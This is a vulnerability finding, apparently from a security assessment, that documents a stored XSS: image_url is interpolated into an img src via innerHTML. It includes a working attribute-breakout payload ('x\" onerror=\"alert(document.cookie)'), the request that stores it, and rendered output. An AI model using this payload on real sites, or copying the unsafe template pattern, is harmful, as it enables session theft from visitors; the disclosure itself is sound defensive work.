# Attribute-Breakout Stored XSS via `image_url` — Evidence (Modified Version)

## Sink

`The APPS/web/views/books.html`, lines 138–150:
```js
container.innerHTML = books.map(book => `
    <div class="book-card">
        <img src="${book.image_url}" alt="${book.title}">
        ...
`).join('');
```

`image_url` is written through `sanitizeHTML(req.body.image_url.trim(), {allowedTags: [], allowedAttributes: {}})` (`server.js:310`), which strips HTML **tags** — a value with no `<`/`>` characters passes through unchanged, including a bare quote character that can break out of the `src="..."` attribute.

## Reproduction — end to end, against the running modified application

**1. Store the payload (admin session required for `/create_book`):**
```
POST /create_book (as admin)
{"title":"Evil Book","author":"Attacker","isbn":"9999999999999","description":"test",
 "image_url":"x\" onerror=\"alert(document.cookie)","quantity":1}
→ HTTP/1.1 200 OK   {"success":true,"message":"Add successful"}
```

**2. Confirm it was stored unmodified:**
```
SELECT title, image_url FROM books WHERE title = 'Evil Book';
→ { title: 'Evil Book', image_url: 'x" onerror="alert(document.cookie)' }
```

**3. Render the exact stored value through the exact template code (jsdom):**
```js
container.innerHTML = [book].map(book => `
    <div class="book-card">
        <img src="${book.image_url}" alt="${book.title}">
        ...
`).join('');
```
**Output:**
```
Rendered <img> outerHTML:
 <img src="x" onerror="alert(document.cookie)" alt="Evil Book">
img.getAttribute('onerror'): alert(document.cookie)
onerror injected as real DOM attribute: true
```

The `src` attribute is truncated to `x`; a genuine, live `onerror` attribute is created.

## Impact

`/create_book` requires an admin session, so planting this requires an administrator (or a compromised admin account). The stored payload is then rendered to **every visitor** of the public `/books` catalog, which requires no login to view.

**Status: Confirmed — Not Fixed.** New finding from this assessment; not covered by the project's own documentation.
